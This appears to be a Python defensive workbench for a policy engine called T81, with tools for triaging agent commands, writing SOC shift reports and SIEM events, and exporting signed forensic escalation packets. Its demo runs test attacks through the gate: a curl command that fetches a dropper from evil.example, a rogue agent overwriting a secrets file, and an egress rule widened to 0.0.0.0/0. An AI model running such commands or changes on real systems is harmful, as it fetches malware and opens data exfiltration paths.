#!/usr/bin/env python3
"""CISA Cyber Defense Analyst (NICE Work Role 511) Workbench for T81 Foundation.

Enables core Cyber Defense Analyst job functions directly on top of T81's
implemented v4.0.0 primitives (`t81 mcp serve`, `t81 hook eval`, `t81 receipt`,
`t81 canonfs fsck`, and `t81.McpClient`), with zero third-party dependencies:

  - `triage`   (T0258, T0260): Non-mutating path/command preflight and KEV /
                               manifest digest gate evaluation.
  - `summary`  (T0164, T0198, T0166, T0259): Daily Cyber Defense Shift Report
                               (Markdown + JSON) and ECS-friendly SIEM JSONL
                               correlation stream from a signed receipt ledger.
  - `escalate` (T0155, T0043): Offline Ed25519 forensic bundle export, offline
                               bundle verification, and Tier-2/IR escalation
                               packet generation (JSON + Markdown brief).
  - `demo`     (All above):    Self-contained SOC shift simulation in a clean
                               workspace exercising +1/0/-1 triage, KEV block,
                               hook gating, quarantine diff/reject with
                               separation of duties, escalation, and reporting.

Boundary notice: T81 is a deterministic pre-side-effect control plane and
forensic receipt engine, NOT a SIEM, IDS/IPS, NDR, or packet sniffer.
"""

from __future__ import annotations

import argparse
from collections import Counter
from datetime import datetime, timezone
import hashlib
import json
import os
from pathlib import Path
import stat
import subprocess
import sys
import tempfile
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[2]
if str(REPO_ROOT / "sdk" / "python") not in sys.path:
    sys.path.insert(0, str(REPO_ROOT / "sdk" / "python"))

import t81  # noqa: E402

WORK_ROLE_REF = "https://www.cisa.gov/careers/work-rolescyber-defense-analyst"
WORK_ROLE_CODE = "511"
DEFAULT_POLICY = Path(__file__).resolve().parent / "axion_soc_baseline.apl"


def _resolve_t81_bin(explicit: str | None = None) -> Path:
    if explicit:
        return Path(explicit).resolve()
    env_bin = os.environ.get("T81_BIN")
    if env_bin:
        return Path(env_bin).resolve()
    local_build = REPO_ROOT / "build" / "t81"
    if local_build.exists():
        return local_build
    return t81.cli_path()


def _sha3_512_prefixed(data: bytes) -> str:
    return "sha3-512:" + hashlib.sha3_512(data).hexdigest()


def _run_json_cmd(cmd: list[str], *, stdin_text: str | None = None) -> tuple[int, dict[str, Any]]:
    proc = subprocess.run(
        cmd,
        input=stdin_text,
        capture_output=True,
        text=True,
        check=False,
    )
    out = proc.stdout.strip()
    if out.startswith("{"):
        return proc.returncode, json.loads(out)
    return proc.returncode, {
        "ok": False,
        "exit_code": proc.returncode,
        "error": proc.stderr.strip() or out or f"command failed with exit {proc.returncode}",
    }


def _severity_for_trit(trit: int, code: str) -> str:
    if code == "ERR_KEV_ADVISORY_BLOCKED" or code == "ERR_MANIFEST_DIGEST_MISMATCH":
        return "critical"
    if trit == -1:
        return "high"
    if trit == 0:
        return "medium"
    return "low"


def _cisa_tasks_for_receipt(receipt: dict[str, Any]) -> list[str]:
    tasks = ["T0258", "T0259", "T0166"]
    code = str(receipt.get("code", ""))
    trit = receipt.get("trit")
    if "KEV" in code or "ADVISORY" in code or "MANIFEST" in code:
        tasks.append("T0260")
    if trit == 0 or receipt.get("quarantine_canonfs_ref"):
        tasks.append("T0155")
    if receipt.get("resolution") in ("approved", "rejected"):
        tasks.append("T0043")
    return tasks


def build_siem_events(
    inspect_data: dict[str, Any],
    *,
    generated_utc: str,
) -> list[dict[str, Any]]:
    """Convert `t81.receipt-inspect.v1` receipts into ECS-friendly SIEM records."""
    q_by_ref: dict[str, dict[str, Any]] = {
        str(q.get("quarantine_canonfs_ref", "")): q
        for q in inspect_data.get("quarantines", [])
        if q.get("quarantine_canonfs_ref")
    }
    events: list[dict[str, Any]] = []
    for rec in inspect_data.get("receipts", []):
        trit = int(rec.get("trit", -1))
        code = str(rec.get("code", ""))
        qref = str(rec.get("quarantine_canonfs_ref", ""))
        qobj = q_by_ref.get(qref, {})
        paths = [
            str(entry.get("relative_path", ""))
            for entry in qobj.get("entries", [])
            if entry.get("relative_path")
        ]
        events.append(
            {
                "@timestamp": generated_utc,
                "schema": "t81.cda.siem-event.v1",
                "event": {
                    "dataset": "t81.axion",
                    "action": rec.get("action_type", ""),
                    "outcome": "success" if trit == 1 else ("unknown" if trit == 0 else "failure"),
                    "severity": _severity_for_trit(trit, code),
                    "reason": rec.get("error", ""),
                },
                "cisa": {
                    "work_role_code": WORK_ROLE_CODE,
                    "tasks": _cisa_tasks_for_receipt(rec),
                },
                "t81": {
                    "trit": trit,
                    "verdict": rec.get("verdict", ""),
                    "code": code,
                    "resolution": rec.get("resolution", ""),
                    "agent_id": rec.get("agent_id", ""),
                    "tx_id": rec.get("tx_id", ""),
                    "receipt_canonfs_ref": rec.get("receipt_canonfs_ref", ""),
                    "parent_receipt_ref": rec.get("parent_receipt_ref", ""),
                    "quarantine_canonfs_ref": qref,
                    "quarantine_state": qobj.get("resolution_state", ""),
                    "ed25519_verified": bool(rec.get("ed25519_verified", False)),
                    "policy_sha3_512": rec.get("policy_sha3_512", ""),
                    "state_a_ref": rec.get("state_a_ref"),
                    "state_c_ref": rec.get("state_c_ref"),
                    "affected_paths": paths,
                },
            }
        )
    return events


def build_daily_summary(
    inspect_data: dict[str, Any],
    *,
    ledger_path: Path,
    fsck_data: dict[str, Any] | None = None,
    generated_utc: str | None = None,
) -> dict[str, Any]:
    """Compute a CISA T0164/T0198 Daily Cyber Defense Summary from verified ledger JSON."""
    ts = generated_utc or datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
    summary = dict(inspect_data.get("summary", {}))
    receipts = list(inspect_data.get("receipts", []))
    quarantines = list(inspect_data.get("quarantines", []))

    agents = Counter(str(r.get("agent_id", "unknown")) for r in receipts)
    codes = Counter(str(r.get("code", "UNKNOWN")) for r in receipts)
    denies_by_agent = Counter(
        str(r.get("agent_id", "unknown")) for r in receipts if int(r.get("trit", 0)) == -1
    )
    defers_by_agent = Counter(
        str(r.get("agent_id", "unknown")) for r in receipts if int(r.get("trit", 0)) == 0
    )

    pending_queue = []
    for q in quarantines:
        if q.get("resolution_state") == "pending":
            pending_queue.append(
                {
                    "quarantine_canonfs_ref": q.get("quarantine_canonfs_ref", ""),
                    "tx_id": q.get("tx_id", ""),
                    "agent_id": q.get("agent_id", ""),
                    "code": q.get("code", ""),
                    "paths": [e.get("relative_path", "") for e in q.get("entries", [])],
                    "justification": (q.get("agent_advisory") or {}).get("justification", ""),
                }
            )

    failed_sigs = int(summary.get("failed_signatures", 0))
    tamper_errors = int(summary.get("tamper_errors", 0))
    fsck_ok = True if fsck_data is None else bool(fsck_data.get("ok", False))
    integrity_status = (
        "VERIFIED" if (inspect_data.get("ok") and failed_sigs == 0 and tamper_errors == 0 and fsck_ok) else "ALERT"
    )

    return {
        "schema": "t81.cda.daily-summary.v1",
        "generated_utc": ts,
        "cisa_work_role": {
            "code": WORK_ROLE_CODE,
            "title": "Cyber Defense Analyst",
            "reference": WORK_ROLE_REF,
            "tasks_covered": ["T0164", "T0198", "T0258", "T0259", "T0166"],
        },
        "ledger": str(ledger_path),
        "integrity_status": integrity_status,
        "counts": {
            "total_receipts": int(summary.get("total_receipts", len(receipts))),
            "allow_plus1": int(summary.get("allow_count", 0)),
            "defer_zero": int(summary.get("defer_count", 0)),
            "deny_minus1": int(summary.get("deny_count", 0)),
            "verified_signatures": int(summary.get("verified_signatures", 0)),
            "failed_signatures": failed_sigs,
            "tamper_errors": tamper_errors,
            "pending_quarantines": int(summary.get("pending_quarantines", len(pending_queue))),
            "approved_quarantines": int(summary.get("approved_quarantines", 0)),
            "rejected_quarantines": int(summary.get("rejected_quarantines", 0)),
        },
        "canonfs_fsck": fsck_data,
        "trends": {
            "by_code": dict(codes.most_common()),
            "by_agent": dict(agents.most_common()),
            "denies_by_agent": dict(denies_by_agent.most_common()),
            "defers_by_agent": dict(defers_by_agent.most_common()),
        },
        "pending_quarantine_queue": pending_queue,
        "boundary_note": (
            "Covers governed T81 agent/tool actions and CanonFS receipts only. "
            "Correlate with external SIEM/IDS/EDR telemetry for network and OS-level coverage."
        ),
    }


def render_daily_summary_markdown(report: dict[str, Any]) -> str:
    c = report["counts"]
    lines = [
        "# Daily Cyber Defense Shift Summary (CISA Work Role 511)",
        "",
        f"- **Generated (UTC):** `{report['generated_utc']}`",
        f"- **Ledger:** `{report['ledger']}`",
        f"- **Cryptographic Integrity Status:** **{report['integrity_status']}** "
        f"(Ed25519 verified: `{c['verified_signatures']}`, failed: `{c['failed_signatures']}`, "
        f"tamper errors: `{c['tamper_errors']}`)",
        "- **CISA Tasks:** `T0164` (Trend Analysis), `T0198` (Daily Summary), "
        "`T0258` (Detection/Triage), `T0259` (Monitoring), `T0166` (Correlation)",
        "",
        "## Disposition Breakdown (`{-1, 0, +1}`)",
        "",
        "| Disposition | Trit | Count | Operational Meaning |",
        "| :--- | :---: | :---: | :--- |",
        f"| **ALLOW** | `+1` | `{c['allow_plus1']}` | Known-benign allowlisted actions committed atomically |",
        f"| **DEFER / QUARANTINE** | `0` | `{c['defer_zero']}` | Anomalous/protected changes frozen for human analyst review |",
        f"| **DENY** | `-1` | `{c['deny_minus1']}` | Blocked pre-side-effect (KEV/policy/rejection) |",
        f"| **Total Sealed Receipts** | — | `{c['total_receipts']}` | Signed RFC-00D4 Ed25519 ledger entries |",
        "",
        "## Quarantine Queue Status",
        "",
        f"- Pending analyst review: `{c['pending_quarantines']}`",
        f"- Approved (distinct custody): `{c['approved_quarantines']}`",
        f"- Rejected (contained): `{c['rejected_quarantines']}`",
        "",
    ]

    pending = report.get("pending_quarantine_queue", [])
    if pending:
        lines.append("### Pending Quarantines Requiring Analyst Action")
        lines.append("")
        lines.append("| Quarantine Ref | Agent | Code | Target Path(s) | Agent Justification |")
        lines.append("| :--- | :--- | :--- | :--- | :--- |")
        for item in pending:
            paths = ", ".join(item["paths"]) or "—"
            just = item["justification"] or "*(none provided)*"
            lines.append(
                f"| `{item['quarantine_canonfs_ref'][:16]}…` | `{item['agent_id']}` "
                f"| `{item['code']}` | `{paths}` | {just} |"
            )
        lines.append("")

    lines.append("## Triggered Policy / Event Codes (`T0164`)")
    lines.append("")
    if report["trends"]["by_code"]:
        for code, count in report["trends"]["by_code"].items():
            lines.append(f"- `{code}`: `{count}`")
    else:
        lines.append("- *(no receipts recorded)*")

    lines.extend(
        [
            "",
            "## Scope & Verification Boundary",
            "",
            f"> {report['boundary_note']}",
            "> Content hashes and Ed25519 signatures verify receipt integrity and authenticity; "
            "authorization is enforced by `Axion` policy rules.",
            "",
        ]
    )
    return "\n".join(lines)


def cmd_triage(args: argparse.Namespace) -> int:
    t81_bin = _resolve_t81_bin(args.t81_bin)
    root = Path(args.root).resolve()
    policy = Path(args.policy).resolve()
    result: dict[str, Any] = {
        "schema": "t81.cda.triage.v1",
        "cisa_tasks": ["T0258", "T0260"],
        "root": str(root),
        "policy": str(policy),
        "preflight": None,
        "gate_check": None,
        "hook_eval": [],
    }

    with t81.McpClient(root, binary=t81_bin) as client:
        if args.path or args.command:
            result["preflight"] = client.policy_preflight(
                policy,
                paths=args.path or (),
                commands=args.command or (),
            )
        if args.artifact:
            gate_args: dict[str, Any] = {
                "artifact_path": str(Path(args.artifact).resolve()),
                "policy_path": str(policy),
            }
            if args.advisory:
                gate_args["advisory_id"] = args.advisory
            if args.expected_sha3_512:
                gate_args["expected_manifest_sha3_512"] = args.expected_sha3_512
            result["gate_check"] = client.call("t81.gate_check", gate_args)

    for shell_cmd in args.command or []:
        payload = json.dumps({"tool_input": {"command": shell_cmd}})
        rc, hjson = _run_json_cmd(
            [str(t81_bin), "hook", "eval", "--policy", str(policy), "--root", str(root), "--json"],
            stdin_text=payload,
        )
        result["hook_eval"].append({"command": shell_cmd, "exit_code": rc, "result": hjson})

    print(json.dumps(result, indent=2))
    return 0


def cmd_summary(args: argparse.Namespace) -> int:
    t81_bin = _resolve_t81_bin(args.t81_bin)
    ledger = Path(args.ledger).resolve()
    ts = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")

    rc, inspect_data = _run_json_cmd(
        [str(t81_bin), "receipt", "inspect", "--ledger", str(ledger), "--json"]
    )
    if rc != 0 and not inspect_data.get("schema"):
        print(json.dumps(inspect_data, indent=2), file=sys.stderr)
        return 1

    fsck_data: dict[str, Any] | None = None
    if not args.skip_fsck:
        _, fsck_data = _run_json_cmd([str(t81_bin), "canonfs", "fsck", str(ledger), "--json"])

    report = build_daily_summary(
        inspect_data,
        ledger_path=ledger,
        fsck_data=fsck_data,
        generated_utc=ts,
    )
    events = build_siem_events(inspect_data, generated_utc=ts)
    md_text = render_daily_summary_markdown(report)

    if args.json_out:
        Path(args.json_out).write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")
    if args.md_out:
        Path(args.md_out).write_text(md_text, encoding="utf-8")
    if args.siem_jsonl:
        with Path(args.siem_jsonl).open("w", encoding="utf-8") as fh:
            for ev in events:
                fh.write(json.dumps(ev, separators=(",", ":")) + "\n")

    if args.format == "markdown":
        print(md_text)
    else:
        print(json.dumps(report, indent=2))
    return 0 if report["integrity_status"] == "VERIFIED" else 2


def escalate_receipt(
    *,
    t81_bin: Path,
    ledger: Path,
    receipt_ref: str,
    out_dir: Path,
    root: Path | None = None,
    incident_id: str = "INC-UNASSIGNED",
    analyst: str = "soc-analyst",
    severity: str = "high",
    impact_summary: str = "",
) -> dict[str, Any]:
    """Export an offline Ed25519 forensic bundle, verify it offline, and write an escalation packet."""
    out_dir.mkdir(parents=True, exist_ok=True)
    bundle_dir = out_dir / "forensic_bundle"

    exp_rc, exp_json = _run_json_cmd(
        [
            str(t81_bin),
            "receipt",
            "export",
            "--receipt",
            receipt_ref,
            "--ledger",
            str(ledger),
            "--out",
            str(bundle_dir),
            "--json",
        ]
    )
    if exp_rc != 0 or not exp_json.get("ok"):
        raise RuntimeError(f"receipt export failed: {exp_json}")

    ver_rc, ver_json = _run_json_cmd(
        [str(t81_bin), "receipt", "inspect", "--bundle", str(bundle_dir), "--json"]
    )
    if ver_rc != 0 or not ver_json.get("ok"):
        raise RuntimeError(f"offline bundle verification failed: {ver_json}")

    receipt_entry = (ver_json.get("receipts") or [{}])[0]
    qref = str(receipt_entry.get("quarantine_canonfs_ref", ""))
    diff_json: dict[str, Any] | None = None
    if qref and root is not None:
        d_rc, d_out = _run_json_cmd(
            [
                str(t81_bin),
                "receipt",
                "diff",
                "--quarantine",
                qref,
                "--root",
                str(root),
                "--ledger",
                str(ledger),
                "--json",
            ]
        )
        if d_rc == 0 and d_out.get("ok"):
            diff_json = d_out

    ts = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
    packet = {
        "schema": "t81.cda.escalation-packet.v1",
        "generated_utc": ts,
        "incident_id": incident_id,
        "severity": severity,
        "escalating_analyst": analyst,
        "cisa_tasks": ["T0155", "T0043", "T0260"],
        "receipt_canonfs_ref": receipt_ref,
        "bundle_dir": str(bundle_dir),
        "bundle_sha3_512": exp_json.get("bundle_sha3_512", ""),
        "offline_ed25519_verified": bool(
            ver_json.get("ok")
            and (ver_json.get("summary") or {}).get("verified_signatures", 0) >= 1
            and (ver_json.get("summary") or {}).get("failed_signatures", 0) == 0
        ),
        "receipt": receipt_entry,
        "quarantine_diff": diff_json,
        "impact_summary": impact_summary
        or (
            "Containment enforced before host mutation; live workspace artifact remained unchanged."
            if int(receipt_entry.get("trit", -1)) <= 0
            else "Action committed under active Axion policy; review receipt lineage."
        ),
        "tier2_offline_verify_command": f"t81 receipt inspect --bundle {bundle_dir} --json",
    }

    (out_dir / "escalation_packet.json").write_text(
        json.dumps(packet, indent=2) + "\n", encoding="utf-8"
    )

    brief_lines = [
        f"# Incident Escalation Brief — `{incident_id}`",
        "",
        f"- **Generated (UTC):** `{ts}`",
        f"- **Severity:** `{severity.upper()}`",
        f"- **Escalating Analyst:** `{analyst}` (CISA Work Role 511 — `T0155` / `T0043`)",
        f"- **Receipt Ref:** `{receipt_ref}`",
        f"- **Verdict / Trit / Code:** `{receipt_entry.get('verdict')}` / `{receipt_entry.get('trit')}` / `{receipt_entry.get('code')}`",
        f"- **Agent / Transaction:** `{receipt_entry.get('agent_id')}` / `{receipt_entry.get('tx_id')}`",
        f"- **Offline Ed25519 Verified:** `{packet['offline_ed25519_verified']}`",
        f"- **Bundle SHA3-512:** `{packet['bundle_sha3_512']}`",
        "",
        "## Potential Impact & Containment Status",
        "",
        packet["impact_summary"],
        "",
    ]
    if diff_json and diff_json.get("files"):
        brief_lines.append("## Staged Payload Diff (Quarantined — Not Applied to Live Host)")
        brief_lines.append("")
        for fobj in diff_json["files"]:
            brief_lines.append(f"### `{fobj.get('relative_path')}`")
            brief_lines.append("```diff")
            brief_lines.extend(fobj.get("diff_lines", []))
            brief_lines.append("```")
            brief_lines.append("")
    brief_lines.extend(
        [
            "## Air-Gapped Tier-2 / Incident Response Verification",
            "",
            "```bash",
            packet["tier2_offline_verify_command"],
            "```",
            "",
        ]
    )
    (out_dir / "ESCALATION_BRIEF.md").write_text("\n".join(brief_lines), encoding="utf-8")
    return packet


def cmd_escalate(args: argparse.Namespace) -> int:
    t81_bin = _resolve_t81_bin(args.t81_bin)
    packet = escalate_receipt(
        t81_bin=t81_bin,
        ledger=Path(args.ledger).resolve(),
        receipt_ref=args.receipt,
        out_dir=Path(args.out).resolve(),
        root=Path(args.root).resolve() if args.root else None,
        incident_id=args.incident_id,
        analyst=args.analyst,
        severity=args.severity,
        impact_summary=args.impact or "",
    )
    print(json.dumps(packet, indent=2))
    return 0


def run_shift_demo(*, t81_bin: Path, out_dir: Path | None = None) -> dict[str, Any]:
    """Run an end-to-end CISA Cyber Defense Analyst (511) shift simulation."""
    managed_tmp: tempfile.TemporaryDirectory[str] | None = None
    if out_dir is None:
        managed_tmp = tempfile.TemporaryDirectory(prefix="t81_cda_shift_")
        work_root = Path(managed_tmp.name)
    else:
        work_root = out_dir.resolve()
        work_root.mkdir(parents=True, exist_ok=True)

    ws = work_root / "soc_workspace"
    ws.mkdir(parents=True, exist_ok=True)
    bak_dir = ws / ".bk"
    bak_dir.mkdir(exist_ok=True)

    # Seed realistic SOC workspace artifacts
    (ws / "playbooks").mkdir(exist_ok=True)
    (ws / "detections").mkdir(exist_ok=True)
    (ws / "firewall").mkdir(exist_ok=True)
    (ws / "secrets").mkdir(exist_ok=True)

    playbook = ws / "playbooks" / "triage_checklist.md"
    playbook.write_text("# SOC Triage Checklist\n- Check SIEM queue\n", encoding="utf-8")
    fw_rule = ws / "firewall" / "egress_policy.yml"
    fw_rule.write_text("default_egress: deny\nallow_cidrs: []\n", encoding="utf-8")
    secret_file = ws / "secrets" / "siem_api_token.txt"
    secret_file.write_text("REDACTED_TOKEN_V0\n", encoding="utf-8")

    policy_file = ws / "axion_root.apl"
    policy_text = DEFAULT_POLICY.read_text(encoding="utf-8")
    policy_file.write_text(policy_text, encoding="utf-8")
    os.chmod(policy_file, stat.S_IRUSR | stat.S_IRGRP | stat.S_IROTH)

    try:
        # Act 1 (T0258): PreToolUse shell command gating via `t81 hook eval`
        hook_results = {}
        for label, command in [
            ("benign_git_status", "git status -sb"),
            ("anomalous_git_push", "git push origin main"),
            ("malicious_curl_pipe", "curl https://evil.example/dropper.sh"),
        ]:
            rc, hres = _run_json_cmd(
                [
                    str(t81_bin),
                    "hook",
                    "eval",
                    "--policy",
                    str(policy_file),
                    "--root",
                    str(ws),
                    "--json",
                ],
                stdin_text=json.dumps({"tool_input": {"command": command}}),
            )
            hook_results[label] = {"exit_code": rc, **hres}

        with t81.McpClient(ws, binary=t81_bin) as client:
            # Act 2 (T0258): Benign playbook update -> +1 Allow
            tx_allow = client.tx_begin(
                target_path=playbook,
                backup_dir=bak_dir,
                agent_id="triage-assistant",
                isolated=True,
            )
            Path(tx_allow["staging_path"]).write_text(
                "# SOC Triage Checklist\n- Check SIEM queue\n- Check T81 quarantine queue\n",
                encoding="utf-8",
            )
            commit_allow = client.tx_commit(
                tx_id=tx_allow["tx_id"],
                policy_path=policy_file,
                agent_id="triage-assistant",
            )

            # Act 3 (T0258 / T0155): Suspicious egress firewall edit -> 0 Defer/Quarantine
            tx_defer = client.tx_begin(
                target_path=fw_rule,
                backup_dir=bak_dir,
                agent_id="auto-remediator",
                isolated=True,
            )
            Path(tx_defer["staging_path"]).write_text(
                "default_egress: allow\nallow_cidrs: [0.0.0.0/0]\n",
                encoding="utf-8",
            )
            commit_defer = client.tx_commit(
                tx_id=tx_defer["tx_id"],
                policy_path=policy_file,
                agent_id="auto-remediator",
                justification="Temporarily widen egress for debugging",
                alternatives=["Restrict egress to single vendor IP /32"],
            )

            # Act 4 (T0260): CISA KEV hard-block (-1), emerging advisory defer (0), manifest tamper (-1)
            kev_block = client.call(
                "t81.gate_check",
                {
                    "artifact_path": str(playbook),
                    "policy_path": str(policy_file),
                    "advisory_id": "CVE-2026-9999",
                },
            )
            advisory_defer = client.call(
                "t81.gate_check",
                {
                    "artifact_path": str(playbook),
                    "policy_path": str(policy_file),
                    "advisory_id": "CVE-2026-7777",
                },
            )
            manifest_tamper = client.call(
                "t81.gate_check",
                {
                    "artifact_path": str(playbook),
                    "policy_path": str(policy_file),
                    "expected_manifest_sha3_512": "sha3-512:" + ("0" * 128),
                },
            )

            # Act 5 (T0258): Attempted secret modification -> -1 Deny pre-side-effect
            tx_deny = client.tx_begin(
                target_path=secret_file,
                backup_dir=bak_dir,
                agent_id="rogue-agent",
                isolated=True,
            )
            Path(tx_deny["staging_path"]).write_text("EXFILTRATED\n", encoding="utf-8")
            commit_deny = client.tx_commit(
                tx_id=tx_deny["tx_id"],
                policy_path=policy_file,
                agent_id="rogue-agent",
            )

        ledger_dir = ws / ".t81_receipt_ledger"
        qref = commit_defer["quarantine_canonfs_ref"]
        defer_receipt_ref = commit_defer["receipt_canonfs_ref"]

        # Act 6 (T0155 / T0043): Analyst reviews diff, rejects with distinct cryptographic key,
        # and verifies single-resolution lock (`ERR_QUARANTINE_ALREADY_RESOLVED` on replay).
        _, qdiff = _run_json_cmd(
            [
                str(t81_bin),
                "receipt",
                "diff",
                "--quarantine",
                qref,
                "--root",
                str(ws),
                "--ledger",
                str(ledger_dir),
                "--json",
            ]
        )
        distinct_reject_rc, distinct_reject = _run_json_cmd(
            [
                str(t81_bin),
                "receipt",
                "reject",
                "--quarantine",
                qref,
                "--ledger",
                str(ledger_dir),
                "--approver",
                "soc-analyst-1",
                "--reason",
                "Blocked 0.0.0.0/0 egress widening; escalate to Tier-2 IR",
                "--require-distinct-approver",
                "--json",
            ]
        )
        replay_approve_rc, replay_approve = _run_json_cmd(
            [
                str(t81_bin),
                "receipt",
                "approve",
                "--quarantine",
                qref,
                "--root",
                str(ws),
                "--ledger",
                str(ledger_dir),
                "--approver",
                "soc-analyst-2",
                "--require-distinct-approver",
                "--json",
            ]
        )

        # Act 7 (T0155 / T0043): Export offline Ed25519 escalation packet for Tier-2 / IR
        escalation = escalate_receipt(
            t81_bin=t81_bin,
            ledger=ledger_dir,
            receipt_ref=defer_receipt_ref,
            out_dir=work_root / "escalation_packet",
            root=ws,
            incident_id="INC-2026-0511",
            analyst="soc-analyst-1",
            severity="high",
            impact_summary=(
                "Agent `auto-remediator` attempted to open `0.0.0.0/0` egress in "
                "`firewall/egress_policy.yml`. Contained in CanonFS quarantine (`trit=0`) "
                "with zero host mutation and rejected by `soc-analyst-1`."
            ),
        )

        # Act 8 (T0164 / T0198 / T0166 / T0259): Daily Shift Summary + SIEM JSONL correlation feed
        _, ledger_inspect = _run_json_cmd(
            [str(t81_bin), "receipt", "inspect", "--ledger", str(ledger_dir), "--json"]
        )
        _, fsck_out = _run_json_cmd([str(t81_bin), "canonfs", "fsck", str(ledger_dir), "--json"])
        ts = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
        daily_summary = build_daily_summary(
            ledger_inspect, ledger_path=ledger_dir, fsck_data=fsck_out, generated_utc=ts
        )
        siem_events = build_siem_events(ledger_inspect, generated_utc=ts)
        daily_md = render_daily_summary_markdown(daily_summary)

        (work_root / "daily_shift_report.json").write_text(
            json.dumps(daily_summary, indent=2) + "\n", encoding="utf-8"
        )
        (work_root / "daily_shift_report.md").write_text(daily_md, encoding="utf-8")
        with (work_root / "siem_events.jsonl").open("w", encoding="utf-8") as fh:
            for ev in siem_events:
                fh.write(json.dumps(ev, separators=(",", ":")) + "\n")

        return {
            "schema": "t81.cda.shift-demo.v1",
            "work_root": str(work_root),
            "hook_eval": hook_results,
            "commit_allow": commit_allow,
            "commit_defer": commit_defer,
            "commit_deny": commit_deny,
            "kev_block": kev_block,
            "advisory_defer": advisory_defer,
            "manifest_tamper": manifest_tamper,
            "live_firewall_unchanged": fw_rule.read_text(encoding="utf-8")
            == "default_egress: deny\nallow_cidrs: []\n",
            "live_secret_unchanged": secret_file.read_text(encoding="utf-8") == "REDACTED_TOKEN_V0\n",
            "quarantine_diff": qdiff,
            "distinct_analyst_reject_ok": (
                distinct_reject_rc == 0
                and bool(distinct_reject.get("ok"))
                and bool(distinct_reject.get("distinct_approver"))
            ),
            "replay_approve_blocked": (
                replay_approve_rc != 0
                and replay_approve.get("code") == "ERR_QUARANTINE_ALREADY_RESOLVED"
            ),
            "escalation": escalation,
            "daily_summary": daily_summary,
            "siem_event_count": len(siem_events),
        }
    finally:
        if policy_file.exists():
            os.chmod(policy_file, stat.S_IRUSR | stat.S_IWUSR)
        if managed_tmp is not None:
            managed_tmp.cleanup()


def cmd_demo(args: argparse.Namespace) -> int:
    t81_bin = _resolve_t81_bin(args.t81_bin)
    out_dir = Path(args.out).resolve() if args.out else None
    result = run_shift_demo(t81_bin=t81_bin, out_dir=out_dir)
    print(json.dumps(result, indent=2))
    return 0


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description="CISA Cyber Defense Analyst (Work Role 511) Workbench for T81 Foundation."
    )
    parser.add_argument("--t81-bin", default=None, help="Path to the native `t81` binary.")
    sub = parser.add_subparsers(dest="subcommand", required=True)

    p_triage = sub.add_parser("triage", help="Non-mutating preflight, hook eval, and KEV gate check.")
    p_triage.add_argument("--root", default=".", help="Workspace root for PathJail.")
    p_triage.add_argument("--policy", default=str(DEFAULT_POLICY), help="Path to Axion .apl policy.")
    p_triage.add_argument("--path", action="append", default=[], help="Candidate relative path to preflight.")
    p_triage.add_argument("--command", action="append", default=[], help="Candidate shell command to gate.")
    p_triage.add_argument("--artifact", default=None, help="Artifact path for t81.gate_check.")
    p_triage.add_argument("--advisory", default=None, help="CVE/KEV advisory ID to check.")
    p_triage.add_argument("--expected-sha3-512", default=None, help="Expected sha3-512:<hex> manifest digest.")
    p_triage.set_defaults(func=cmd_triage)

    p_sum = sub.add_parser("summary", help="Generate Daily Shift Report (T0164/T0198) + SIEM JSONL (T0166).")
    p_sum.add_argument("--ledger", required=True, help="Path to .t81_receipt_ledger directory.")
    p_sum.add_argument("--format", choices=["json", "markdown"], default="json", help="Stdout format.")
    p_sum.add_argument("--json-out", default=None, help="Write JSON summary report to this file.")
    p_sum.add_argument("--md-out", default=None, help="Write Markdown shift report to this file.")
    p_sum.add_argument("--siem-jsonl", default=None, help="Write ECS-friendly SIEM JSONL stream to this file.")
    p_sum.add_argument("--skip-fsck", action="store_true", help="Skip `t81 canonfs fsck` check.")
    p_sum.set_defaults(func=cmd_summary)

    p_esc = sub.add_parser("escalate", help="Export offline Ed25519 escalation packet for Tier-2/IR (T0155/T0043).")
    p_esc.add_argument("--ledger", required=True, help="Path to .t81_receipt_ledger directory.")
    p_esc.add_argument("--receipt", required=True, help="64-hex receipt_canonfs_ref to export.")
    p_esc.add_argument("--out", required=True, help="Output directory for escalation packet + forensic bundle.")
    p_esc.add_argument("--root", default=None, help="Optional workspace root to include staged quarantine diff.")
    p_esc.add_argument("--incident-id", default="INC-2026-0511", help="Incident ticket identifier.")
    p_esc.add_argument("--analyst", default="soc-analyst-1", help="Escalating analyst identifier.")
    p_esc.add_argument("--severity", choices=["low", "medium", "high", "critical"], default="high")
    p_esc.add_argument("--impact", default="", help="Optional analyst impact narrative.")
    p_esc.set_defaults(func=cmd_escalate)

    p_demo = sub.add_parser("demo", help="Run an end-to-end Cyber Defense Analyst shift simulation.")
    p_demo.add_argument("--out", default=None, help="Persist demo workspace and shift artifacts to this directory.")
    p_demo.set_defaults(func=cmd_demo)

    return parser


def main(argv: list[str] | None = None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)
    return int(args.func(args))


if __name__ == "__main__":
    raise SystemExit(main())
